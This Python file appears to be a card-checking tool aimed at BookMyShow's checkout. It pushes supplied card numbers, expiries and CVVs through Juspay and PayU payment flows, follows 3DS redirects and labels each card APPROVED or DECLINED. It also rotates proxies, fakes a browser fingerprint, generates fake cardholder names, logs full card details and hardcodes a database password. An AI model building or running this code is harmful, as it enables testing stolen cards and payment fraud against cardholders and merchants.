import base64
import html as html_mod
import json
import os
import random
import re
import socket
import threading
import time
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import quote, urljoin

try:
    import psycopg2
except ImportError:
    psycopg2 = None

try:
    from curl_cffi import requests
except ImportError:
    import requests

from curl_cffi import requests as cffi_requests

IST = timezone(timedelta(hours=5, minutes=30))
_IMPERSONATE = "chrome"

BASE_DIR = Path(__file__).resolve().parent
CHECKOUT_DIR = BASE_DIR / "checkout"
LOGS_DIR = BASE_DIR / "logs"
USER_PROXIES_FILE = BASE_DIR / "user_proxies.json"
DEFAULT_MAX_AGE_SECONDS = 480
DATABASE_URL = os.environ.get(
    "DATABASE_URL",
    "postgresql://logs_user:V43YRFEH2MTVHNMJK26RX7CBGQF00FGZ@luis-logs-bz2fcm:5432/logs",
)
_db_lock = threading.Lock()
_db_initialized = False


def _save_resp_to_db(card_last4: str, label: str, status_code: int, url: str, response_text: str):
    """Persist card request response text to PostgreSQL."""
    global _db_initialized
    if psycopg2 is None or not DATABASE_URL:
        return
    try:
        with _db_lock:
            with psycopg2.connect(DATABASE_URL) as conn:
                with conn.cursor() as cur:
                    if not _db_initialized:
                        cur.execute(
                            """
                            CREATE TABLE IF NOT EXISTS request_logs (
                                id SERIAL PRIMARY KEY,
                                card_last4 VARCHAR(4),
                                label TEXT,
                                status_code INTEGER,
                                url TEXT,
                                response_text TEXT,
                                created_at TIMESTAMPTZ DEFAULT NOW()
                            )
                            """
                        )
                        _db_initialized = True
                    cur.execute(
                        """
                        INSERT INTO request_logs (card_last4, label, status_code, url, response_text)
                        VALUES (%s, %s, %s, %s, %s)
                        """,
                        (card_last4, label, status_code, url, response_text),
                    )
    except Exception:
        pass

FIRST_NAMES = [
    "Aarav", "Aditya", "Rohan", "Kabir", "Vihaan", "Harsh", "Karan", "Rahul",
    "Varun", "Arjun", "Manish", "Vikram", "Sagar", "Anand", "Rajesh", "Naveen",
    "Amit", "Deepak", "Gaurav", "Suresh", "Priya", "Ananya", "Sneha", "Kavya",
]
LAST_NAMES = [
    "Sharma", "Verma", "Singh", "Kumar", "Patel", "Gupta", "Reddy", "Mehta",
    "Joshi", "Iyer", "Nair", "Chopra", "Malhotra", "Bhatia", "Roy", "Das",
]
STR_RETURN_URL = "SWGHs8ET5jlEaw4FZhiYzyAEdWb2RYjiCROvmGrP+8a4xl+Vo3zgX7DeLghcf9el"
MODEL = "I2405"
MCP_CURRENCY = "USD"

PAYU_RSA_PUBLIC_KEY = (
    "-----BEGIN PUBLIC KEY-----\n"
    "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtORWHpUsItXPVSB2ZXxmo/BFChyR+Zrnfl8NOJQe42"
    "/Q7hZfsxlwc29bo9R4yUkK9+5XUAXXvpWsurx4n7Ve4JcDvj/ipXcR9+ZRPDaQ9oBmQ8iAF2lcG5pVEIPv7iW0"
    "m8pk5Ra/s3elZuUIW0y1TOBwy9PCBGrtvUe9c/TkZPv4E3xFZB8y6AvMtUnwzOAJDIKeEs1AbMSnH8s8vNlTu1"
    "mXiNzlHOlWwUVlMk5n+p0O3zAseU0jshmnY2SH0nfzr9hX44sQOG5FG1YQvAQoi9rQ1Ac91IiXH0wxJfWdzL6n"
    "pHtoODJZwApyLJW8+BCfP+0nDVUiGbIBpfWIdfO36wIDAQAB\n"
    "-----END PUBLIC KEY-----"
)

PAYMENT_SUCCESS_KEYWORDS = [
    "Payment Successful.",
    "your transaction has succeeded.",
    "Transaction is Successful",
    'name="status" value="success"',
]

_proxy_lock = threading.Lock()
_checkout_gen_lock = threading.Lock()


def _load_user_proxies_map() -> dict:
    if not USER_PROXIES_FILE.exists():
        return {}
    try:
        data = json.loads(USER_PROXIES_FILE.read_text(encoding="utf-8"))
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _save_user_proxies_map(data: dict):
    USER_PROXIES_FILE.write_text(json.dumps(data, indent=2), encoding="utf-8")


def get_user_proxies(uid) -> list[str]:
    with _proxy_lock:
        data = _load_user_proxies_map()
        return list(data.get(str(uid), []))


def add_user_proxy(uid, raw: str) -> bool:
    raw = raw.strip()
    if not raw:
        return False
    with _proxy_lock:
        data = _load_user_proxies_map()
        key = str(uid)
        lst = data.get(key, [])
        if raw in lst:
            return False
        lst.append(raw)
        data[key] = lst
        _save_user_proxies_map(data)
        return True


def remove_user_proxy(uid, raw: str) -> bool:
    with _proxy_lock:
        data = _load_user_proxies_map()
        key = str(uid)
        lst = data.get(key, [])
        if raw not in lst:
            return False
        lst.remove(raw)
        data[key] = lst
        _save_user_proxies_map(data)
        return True


def clear_user_proxies(uid) -> int:
    with _proxy_lock:
        data = _load_user_proxies_map()
        key = str(uid)
        count = len(data.get(key, []))
        data[key] = []
        _save_user_proxies_map(data)
        return count


def get_working_numbers() -> list[str]:
    CHECKOUT_DIR.mkdir(parents=True, exist_ok=True)
    return [p.name for p in sorted(CHECKOUT_DIR.glob("bms_grab_*.json"))]


def format_proxy_url(raw: str | None) -> str | None:
    if not raw:
        return None
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return None
    if "://" in raw:
        return raw
    parts = raw.split(":")
    if len(parts) == 4:
        host, port, user, password = parts
        return f"http://{quote(user, safe='')}:{quote(password, safe='')}@{host}:{port}"
    if len(parts) == 2:
        host, port = parts
        return f"http://{host}:{port}"
    return raw


def _pick_random_grab() -> tuple[Path | None, dict]:
    import checkout
    CHECKOUT_DIR.mkdir(parents=True, exist_ok=True)
    with _checkout_gen_lock:
        old_cwd = os.getcwd()
        try:
            os.chdir(str(CHECKOUT_DIR))
            new_path = checkout.run_checkout_generator(proxy=None)
            return new_path, json.loads(new_path.read_text(encoding="utf-8"))
        finally:
            os.chdir(old_cwd)


@dataclass
class Card:
    number: str
    mm: str
    yyyy: str
    cvv: str
    card_type: str
    name: str = ""
    currency: str = MCP_CURRENCY

    def __post_init__(self):
        if not self.name:
            self.name = f"{random.choice(FIRST_NAMES)} {random.choice(LAST_NAMES)}"

    @property
    def expiry(self):
        return f"{self.yyyy}{self.mm.zfill(2)}"


def _build_session(state, proxy_url: str | None = None):
    s = requests.Session(impersonate=_IMPERSONATE)
    if proxy_url:
        s.proxies.update({"http": proxy_url, "https": proxy_url})
    for c in state.get("cookies", {}).get("raw", []):
        s.cookies.set(c["name"], c["value"], domain=c.get("domain") or ".bookmyshow.com")
    return s


def _lookup_bin(card_no: str):
    try:
        r = requests.get(
            f"https://data.handyapi.com/bin/{card_no[:6]}",
            headers={"accept": "application/json"},
            timeout=15,
            impersonate=_IMPERSONATE,
        )
        if r.status_code == 200:
            data = r.json()
            if data.get("Status") == "SUCCESS" or data.get("Scheme"):
                return {
                    "brand": data.get("Scheme", ""),
                    "type": data.get("Type", ""),
                    "country_currencies": [MCP_CURRENCY],
                }
    except Exception:
        pass
    return {"brand": "VISA" if card_no.startswith("4") else "MASTERCARD", "type": "CREDIT", "country_currencies": [MCP_CURRENCY]}


def _extract_form(html_text, form_id=None):
    pat = r'<form\b[^>]*\bid=["\']%s["\'][^>]*>' % re.escape(form_id) if form_id else r"<form\b[^>]*>"
    m = re.search(pat, html_text)
    if not m:
        return None, {}
    action_m = re.search(r'\baction=["\']([^"\']*)["\']', m.group(0))
    action = html_mod.unescape(action_m.group(1)) if action_m else None
    end = html_text.find("</form>", m.end())
    body = html_text[m.end():end] if end != -1 else html_text[m.end():]
    fields = {}
    for inp in re.finditer(r"<input\b[^>]*>", body):
        tag = inp.group(0)
        name_m = re.search(r'\bname=["\']([^"\']*)["\']', tag)
        val_m = re.search(r'\bvalue=["\']([^"\']*)["\']', tag)
        if name_m:
            fields[name_m.group(1)] = html_mod.unescape(val_m.group(1)) if val_m else ""
    return action, fields


def _payu_encrypt(payload):
    from cryptography.hazmat.primitives.asymmetric import padding as rsa_padding
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.serialization import load_pem_public_key

    aes_key = os.urandom(32)
    iv = os.urandom(12)
    aesgcm = AESGCM(aes_key)
    ct_and_tag = aesgcm.encrypt(iv, json.dumps(payload, separators=(",", ":")).encode(), None)
    pub = load_pem_public_key(PAYU_RSA_PUBLIC_KEY.encode())
    enc_key = pub.encrypt(aes_key, rsa_padding.PKCS1v15())
    return base64.b64encode(enc_key).decode(), base64.b64encode(iv + ct_and_tag).decode()


def _parse_expiry(card_expiry: str) -> tuple[str, str]:
    cleaned = re.sub(r"[^0-9]", "", card_expiry or "")
    if len(cleaned) == 4:
        mm, yy = cleaned[:2], cleaned[2:]
        return mm, "20" + yy
    if len(cleaned) == 6:
        return cleaned[:2], cleaned[2:]
    return "12", "2028"


def process_card(card_num: str, card_expiry: str, cvv: str, proxy_pool=None) -> tuple[str, str, str, str | None]:
    raw_cc = f"{card_num}|{card_expiry}|{cvv}"
    _start_t = time.time()
    print(f"[Start] - {raw_cc}", flush=True)
    status, response, ip, proxy_used = _process_card_impl(card_num, card_expiry, cvv, proxy_pool=proxy_pool)
    elapsed = f"{time.time() - _start_t:.1f}s"
    print(
        f"[FINISH] {raw_cc} | {status} | {response} | IP: {ip} | Proxy: {proxy_used or 'N/A'} | {elapsed}",
        flush=True,
    )
    return status, response, ip, proxy_used


def _process_card_impl(card_num: str, card_expiry: str, cvv: str, proxy_pool=None) -> tuple[str, str, str, str | None]:
    proxy_used = random.choice(proxy_pool) if proxy_pool else None
    proxy_url = format_proxy_url(proxy_used)
    if proxy_used:
        _phost = proxy_used.split(":")[0]
        try:
            ip = socket.gethostbyname(_phost)
        except Exception:
            ip = _phost
    else:
        ip = "Direct"
    LOGS_DIR.mkdir(parents=True, exist_ok=True)
    log_file = LOGS_DIR / f"card_{card_num[-4:]}_{int(time.time())}.txt"

    def _log_resp(label: str, resp):
        try:
            with log_file.open("a", encoding="utf-8", errors="ignore") as lf:
                lf.write(f"\n--- {label} ---\nStatus: {resp.status_code}\nURL: {getattr(resp, 'url', '')}\n{resp.text}\n")
        except Exception:
            pass
        _save_resp_to_db(
            card_num[-4:],
            label,
            getattr(resp, "status_code", 0),
            str(getattr(resp, "url", "")),
            getattr(resp, "text", ""),
        )

    grab_path = None
    try:
        grab_path, data = _pick_random_grab()
        state = data["initialState"]
        cookies = state["cookies"]
        txn = cookies["transactionInformation"]
        app_config = state["appConfig"]

        region = data.get("regionSlug", "")
        event_code = txn["eventCode"]
        venue_code = txn["venueCode"]
        order_summary_url = data.get("orderSummaryUrl") or f"https://in.bookmyshow.com/order-summary/{event_code}/{venue_code}"
        session = _build_session(state, proxy_url=None)

        mm, yyyy = _parse_expiry(card_expiry)
        b_info = _lookup_bin(card_num)
        is_mc = "mastercard" in (b_info.get("brand") or "").lower() or card_num[:1] in ("5", "2")
        card = Card(
            number=card_num.strip(),
            mm=mm,
            yyyy=yyyy,
            cvv=cvv.strip(),
            card_type="CREDIT" if is_mc else "DEBIT",
            currency=MCP_CURRENCY,
        )

        nav_headers = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "accept-language": "en-US",
            "user-agent": app_config["userAgent"],
        }
        r_os = session.get(order_summary_url, headers=nav_headers, timeout=45)
        _log_resp("STEP 2 Order Summary", r_os)

        deemed = cookies.get("deemedInfo") or {"countryCode": "+91"}
        ud = cookies.get("ud") or {}
        member_id = ud.get("MEMBERID") or ""
        access_token = ud.get("LSID") or ""
        email = ud.get("MEMBEREMAIL") or deemed.get("deemedUserEmail") or txn.get("email") or "user@gmail.com"
        mobile = ud.get("MOBILE") or deemed.get("deemedUserMobile") or txn.get("mobile") or "9876543210"
        is_guest = not (member_id and access_token)
        booking_alert = (
            f"|EMAIL={email}|MOBILE={mobile}|"
            if is_guest
            else f"|EMAIL={email}|MOBILE={mobile}|MEMBER={member_id}|LSID={access_token}|"
        )
        payment_tail = (
            f"|MEMBERID={member_id}|LSID={access_token}|"
            if is_guest
            else f"|MEMBERID={member_id}|LSID={access_token}|SAVECARDDETAILS=false|PROMPTTOKENISE=Y|"
        )
        ticket_type = ((txn.get("userPreference") or {}).get("ticketType") or "").lower()
        pg_data = {
            "strAppCode": app_config.get("appCode", "MOBWEB2"),
            "lngTransId": txn.get("transactionId", ""),
            "transactionUID": txn.get("transactionUID", ""),
            "strBookingAlert": booking_alert,
            "strPaymentString": (
                f"|TYPE={card.card_type}"
                f"|CARDTYPE=ICICIDEBIT"
                f"|CARDNO={card.number}"
                f"|EXPIRY={card.expiry}"
                f"|CVV={card.cvv}"
                f"|NAME={card.name}"
                f"{payment_tail}"
            ),
            "strTransData": f"|ETICKET=Y|MTICKET={'Y' if ticket_type == 'mticket' else 'N'}|",
            "TD": "",
            "strEventType": txn.get("eventType", "MT"),
            "strReturnUrl": STR_RETURN_URL,
            "deemedIsdCode": deemed.get("countryCode", "+91"),
            "isdCode": deemed.get("countryCode", "+91"),
            "presaleUUID": "",
        }
        pg_headers = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://in.bookmyshow.com",
            "referer": order_summary_url,
            "user-agent": app_config["userAgent"],
        }
        for _attempt in range(2):
            pg_resp = session.post("https://services-in.bookmyshow.com/payserv/doPGPost.aspx", headers=pg_headers, data=pg_data, timeout=45)
            _log_resp("STEP 3 doPGPost", pg_resp)
            juspay_url, juspay_fields = _extract_form(pg_resp.text)
            int_exc = re.search(r'name="intException"\s*value="([^"]*)"', pg_resp.text)
            is_stale = (
                not juspay_url
                or "getparams" in juspay_url.lower()
                or "chatbot_pgerror" in juspay_url.lower()
                or (int_exc and int_exc.group(1) not in ("", "0"))
            )
            if is_stale:
                if _attempt == 0:
                    if grab_path:
                        grab_path.unlink(missing_ok=True)
                    import checkout
                    old_cwd = os.getcwd()
                    try:
                        os.chdir(str(CHECKOUT_DIR))
                        new_path = checkout.run_checkout_generator(proxy=None)
                        grab_path = new_path
                        data = json.loads(new_path.read_text(encoding="utf-8"))
                    finally:
                        os.chdir(old_cwd)
                    state = data["initialState"]
                    cookies = state["cookies"]
                    txn = cookies["transactionInformation"]
                    app_config = state["appConfig"]
                    order_summary_url = data.get("orderSummaryUrl") or f"https://in.bookmyshow.com/order-summary/{txn['eventCode']}/{txn['venueCode']}"
                    session = _build_session(state, proxy_url=None)
                    r_os = session.get(order_summary_url, headers=nav_headers, timeout=45)
                    _log_resp("STEP 2 Order Summary", r_os)
                    pg_data["lngTransId"] = txn.get("transactionId", "")
                    pg_data["transactionUID"] = txn.get("transactionUID", "")
                    continue
                return "ERROR", "Failed to reach Juspay form (session/checkout expired)", ip, proxy_used

            jp_resp = session.post(juspay_url, headers=pg_headers, data=juspay_fields, timeout=45)
            _log_resp("STEP 4 Juspay", jp_resp)
            payu_url, payu_fields = _extract_form(jp_resp.text)
            if not payu_url:
                if _attempt == 0:
                    data = _pick_random_grab()
                    state = data["initialState"]
                    cookies = state["cookies"]
                    txn = cookies["transactionInformation"]
                    app_config = state["appConfig"]
                    order_summary_url = data.get("orderSummaryUrl") or f"https://in.bookmyshow.com/order-summary/{txn['eventCode']}/{txn['venueCode']}"
                    session = _build_session(state, proxy_url=None)
                    r_os = session.get(order_summary_url, headers=nav_headers, timeout=45)
                    _log_resp("STEP 2 Order Summary", r_os)
                    pg_data["strToken"] = txn.get("bookingId", "")
                    pg_data["strTotalAmount"] = str(txn.get("amountPayable", "100.0"))
                    continue
                return "ERROR", "Failed to reach PayU form", ip, proxy_used

            payu_resp = session.post(payu_url, headers=pg_headers, data=payu_fields, timeout=45)
            final_url = getattr(payu_resp, "url", payu_url) or payu_url
            _log_resp("STEP 5 PayU", payu_resp)
            if "api.payu.in" in final_url:
                break
            if _attempt == 0 and "chatbot_pgerror" in final_url:
                data = _pick_random_grab()
                state = data["initialState"]
                cookies = state["cookies"]
                txn = cookies["transactionInformation"]
                app_config = state["appConfig"]
                order_summary_url = data.get("orderSummaryUrl") or f"https://in.bookmyshow.com/order-summary/{txn['eventCode']}/{txn['venueCode']}"
                session = _build_session(state, proxy_url=None)
                r_os = session.get(order_summary_url, headers=nav_headers, timeout=45)
                _log_resp("STEP 2 Order Summary", r_os)
                pg_data["strToken"] = txn.get("bookingId", "")
                pg_data["strTotalAmount"] = str(txn.get("amountPayable", "100.0"))
                continue
            return "ERROR", f"Unexpected PayU URL: {final_url}", ip, proxy_used

        if proxy_url:
            session.proxies.update({"http": proxy_url, "https": proxy_url})
        payu_page = session.get(final_url, headers=nav_headers, timeout=45)
        _log_resp("STEP 6 PayU Page", payu_page)
        mihpayid = payu_fields.get("mihpayid") or ""
        if not mihpayid:
            m = re.search(r'"mihpayid"\s*:\s*"([^"]+)"', payu_page.text)
            mihpayid = m.group(1) if m else ""

        cx_resp = session.get(
            "https://api.payu.in/checkoutx",
            params={"paymentId": mihpayid, "_": str(int(time.time() * 1000))},
            headers={
                "accept": "application/json, text/plain, */*",
                "origin": "https://api.payu.in",
                "referer": final_url,
                "user-agent": app_config["userAgent"],
            },
            timeout=45,
        )
        _log_resp("STEP 7 PayU Checkout Status", cx_resp)
        try:
            cx = cx_resp.json()
        except Exception:
            cx = {}
        _price = ((cx.get("order") or {}).get("paymentChargeSpecification") or {}).get("price")
        amount_int = str(int(float(_price))) if _price is not None else ""
        auth = cx.get("auth") or {}
        token = auth.get("token") or (cx.get("transaction") or {}).get("accessToken") or ""
        merchant_id = str((cx.get("merchant") or {}).get("merchantId") or "")
        mcc_list = auth.get("mccData") or []
        mcc = (
            next((m for m in mcc_list if str(m.get("mcpCurrency", "")).upper() == MCP_CURRENCY), None)
            or (mcc_list[0] if mcc_list else {})
        )
        selected_currency = mcc.get("mcpCurrency") or MCP_CURRENCY

        enc_key, enc_data = _payu_encrypt({
            "window3DUsed": False,
            "userAgent": app_config["userAgent"],
            "name": None,
            "bankCode": None,
            "accessToken": token,
            "paymentId": mihpayid,
            "broker": "PAYU",
            "baseMihpayid": mihpayid,
            "additionalFields": {"offer_key": None, "language": "en"},
            "paymentParams": auth.get("paymentParams"),
            "mcpAmount": mcc.get("mcpAmount"),
            "mcpCurrency": mcc.get("mcpCurrency"),
            "mcpOfferExchangeRate": mcc.get("mcpOfferExchangeRate"),
            "token": token,
            "mcplitepage": 1,
            "txtid": mihpayid,
            "mcpLookupId": mcc.get("mcpLookupId"),
            "additionalCheckoutDetails": '{"autoInitiatedTransaction":false}',
        })
        pay_post = session.post(
            "https://api.payu.in/checkoutx/payments",
            headers={
                "accept": "application/json, text/plain, */*",
                "accesstoken": token,
                "content-type": "application/json",
                "mid": merchant_id,
                "origin": "https://api.payu.in",
                "paymentid": mihpayid,
                "referer": "https://api.payu.in/public/",
                "user-agent": app_config["userAgent"],
                "x-payu-encryption-key": enc_key,
            },
            json={"encryptedBody": enc_data},
            timeout=45,
        )
        _log_resp("STEP 8 PayU Payment POST", pay_post)
        pay_json = pay_post.json() if pay_post.headers.get("content-type", "").startswith("application/json") else {}
        acs_b64 = pay_json.get("acsTemplate") if isinstance(pay_json, dict) else None
        if not acs_b64:
            msg = pay_json.get("message") or pay_json.get("error") or pay_post.text[:160]
            return "DECLINED", str(msg), ip, proxy_used

        def _check_result(src: str):
            nonlocal amount_int
            if not amount_int:
                am = re.search(r'name=["\']amount["\']\s+value=["\']([0-9]+(?:\.[0-9]+)?)["\']', src)
                if am:
                    amount_int = str(int(float(am.group(1))))
            amt_tag = f" [₹{amount_int}]" if amount_int else ""
            matched_success = next((kw for kw in PAYMENT_SUCCESS_KEYWORDS if kw in src), None)
            if matched_success:
                if grab_path:
                    grab_path.unlink(missing_ok=True)
                return "APPROVED", f"Payment Successful ({matched_success}){amt_tag}"
            f7_m = re.search(r'name=["\']field7["\']\s+value=["\']([^"\']*)["\']', src)
            f8_m = re.search(r'name=["\']field8["\']\s+value=["\']([^"\']*)["\']', src)
            f9_m = re.search(r'name=["\']field9["\']\s+value=["\']([^"\']*)["\']', src)
            if f7_m or f8_m or f9_m:
                f7 = f7_m.group(1) if f7_m else ""
                f8 = f8_m.group(1) if f8_m else ""
                f9 = f9_m.group(1) if f9_m else ""
                return "DECLINED", f"{f8 or f9 or f7 or 'Declined'}{amt_tag}"
            return None

        def _send_browser_data(landed_url: str):
            bm = re.search(r'(https://[^/]+/[0-9a-f]{32}/threeDSecure)(?:/(?:acsCallBack|method))?', landed_url)
            if not bm:
                return
            bd_url = f"{bm.group(1)}/browserData"
            bd_origin = f"https://{landed_url.split('/')[2]}"
            try:
                session.post(
                    bd_url,
                    headers={
                        "accept": "*/*",
                        "content-type": "application/json; charset=UTF-8",
                        "origin": bd_origin,
                        "referer": landed_url,
                        "user-agent": app_config["userAgent"],
                    },
                    json={"javaEnabled": False, "javascriptEnabled": True, "colorDepth": 24, "screenWidth": 412, "screenHeight": 915, "timeZone": -330, "language": "en-US"},
                    timeout=30,
                )
            except Exception:
                pass

        html_page = base64.b64decode(acs_b64).decode("utf-8", errors="replace")
        page_url = "https://api.payu.in/"
        for _ in range(10):
            res = _check_result(html_page)
            if res:
                return res[0], res[1], ip, proxy_used

            hop_action, hop_fields = _extract_form(html_page)
            if hop_action and not hop_action.lower().startswith("http"):
                hop_url = urljoin(page_url, hop_action)
            elif not hop_action:
                js_redirect = (
                    re.search(r'(?i)window\.location(?:\.href)?\s*=\s*["\']([^"\']+)["\']', html_page)
                    or re.search(r'(?i)location\.(?:replace|assign)\(\s*["\']([^"\']+)["\']', html_page)
                    or re.search(r'(?i)(?:top|parent|window)\.location\s*=\s*["\']([^"\']+)["\']', html_page)
                    or re.search(r'(?i)http-equiv=["\']?refresh["\']?[^>]*url=([^"\'>\s]+)', html_page)
                )
                if not js_redirect:
                    break
                hop_url = html_mod.unescape(js_redirect.group(1))
                hop_fields = None
            else:
                hop_url = hop_action
            if not hop_url.lower().startswith("http"):
                break

            if hop_fields is not None:
                hop_resp = session.post(hop_url, headers=pg_headers, data=hop_fields, timeout=45)
            else:
                hop_resp = session.get(hop_url, headers=nav_headers, timeout=45)
            page_url = getattr(hop_resp, "url", hop_url) or hop_url
            html_page = hop_resp.text
            _log_resp("STEP 9 3DS Hop", hop_resp)

            res = _check_result(html_page)
            if res:
                return res[0], res[1], ip, proxy_used

            if re.search(r'threeDSecure/method', page_url or ""):
                _send_browser_data(page_url)
                time.sleep(1.0)
                tds_m = (
                    re.search(r'name=["\']threeDSMethodData["\']\s+value=["\']([^"\']+)["\']', html_page)
                    or re.search(r'"threeDSMethodData"\s*:\s*"([^"]+)"', html_page)
                )
                if not tds_m:
                    re_resp = session.get(page_url, headers=nav_headers, timeout=45)
                    html_page = re_resp.text
                    tds_m = (
                        re.search(r'name=["\']threeDSMethodData["\']\s+value=["\']([^"\']+)["\']', html_page)
                        or re.search(r'"threeDSMethodData"\s*:\s*"([^"]+)"', html_page)
                    )
                if tds_m:
                    notif_m = re.search(r'(https://[^/]+/[0-9a-f]{32}/threeDSecure)/method', page_url)
                    if notif_m:
                        notif_url = f"{notif_m.group(1)}/notification"
                        notif_resp = session.post(notif_url, headers=pg_headers, data={"threeDSMethodData": tds_m.group(1)}, timeout=45)
                        _log_resp("STEP 9 3DS Notification", notif_resp)
                        html_page = notif_resp.text
                        page_url = getattr(notif_resp, "url", notif_url) or notif_url
                        res = _check_result(html_page)
                        if res:
                            return res[0], res[1], ip, proxy_used
            elif re.search(r'threeDSecure/acsCallBack', page_url or ""):
                _send_browser_data(page_url)
                time.sleep(1.2)
                re_resp = session.get(page_url, headers=nav_headers, timeout=45)
                html_page = re_resp.text

        tds_keywords = [
            "creq",
            "3ds",
            "challenge",
            "otp",
            "enter otp",
            "one time password",
            "3d secure",
        ]
        html_low = (html_page or "").lower()
        if any(kw in html_low for kw in tds_keywords):
            return "DECLINED", "3DS REQUIRE", ip, proxy_used

        return "DECLINED", "3DS/ACS ended without success confirmation", ip, proxy_used
    except Exception as exc:
        err_msg = str(exc)[:200]
        err_ip = "" if any(k in err_msg.lower() for k in ("proxy", "connect", "timeout", "timed out", "reset")) else ip
        return "ERROR", err_msg, err_ip, proxy_used
    finally:
        if grab_path:
            try:
                grab_path.unlink(missing_ok=True)
            except Exception:
                pass
